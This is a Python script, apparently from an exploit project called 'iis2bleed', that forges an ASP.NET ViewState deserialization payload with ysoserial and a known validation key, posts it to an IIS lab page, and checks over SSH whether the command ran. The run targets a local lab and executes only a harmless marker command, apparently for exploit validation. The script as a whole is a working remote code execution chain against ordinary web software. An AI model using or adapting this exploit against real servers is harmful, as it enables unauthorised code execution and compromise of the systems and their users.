"""Controlled delivery comparison for the ViewState RCE stage."""
import os, sys, subprocess, base64
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import iis2bleed_universal as core
import iis2bleed_rce as rce

# Lab machineKey and VM password are not committed; export them to run this.
REAL = os.environ.get("LAB_VALIDATION_KEY", "")
LAB_PASSWORD = os.environ.get("LAB_PASSWORD", "")
HOST, PORT, TLS, PATH = "127.0.0.1", 18443, True, "/iis2bleed/app.aspx"

def ssh(cmd):
    return subprocess.run(
        ["sshpass", "-p", LAB_PASSWORD, "ssh",
         "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
         "-p", "2222", "windows@127.0.0.1", cmd],
        capture_output=True, text=True).stdout.strip()

def main():
    marker = sys.argv[1]
    command = f"cmd /c echo DELIVERY-OK > {marker}"
    ys = r"C:\lab\ysoserial\Release\ysoserial.exe"
    payload = ssh(f'{ys} -p ViewState -g TypeConfuseDelegate -c "{command}" '
                  f'--generator=8DC67581 --validationalg=HMACSHA256 '
                  f'--validationkey={REAL} --showraw')
    print("payload chars:", len(payload))

    html = core.fetch_page(HOST, PORT, TLS, PATH, insecure=True)
    hidden, submits, others, generator = rce.parse_form(html)

    for label, ev in (("empty-eventvalidation", ""),
                      ("real-eventvalidation", hidden.get("__EVENTVALIDATION", ""))):
        fields = dict(hidden)
        fields["__VIEWSTATE"] = payload
        fields["__VIEWSTATEGENERATOR"] = generator
        fields["__EVENTVALIDATION"] = ev
        fields.update(submits)
        fields.update(others)
        ssh(f"Remove-Item {marker} -ErrorAction SilentlyContinue")
        status, body = rce.post_form(HOST, PORT, TLS, PATH, fields, insecure=True)
        import time
        time.sleep(1.5)
        exists = ssh(f"if (Test-Path {marker}) {{ Get-Content {marker} }} else {{ 'MISSING' }}")
        print(f"[{label}] status={status} marker={exists!r}")

main()
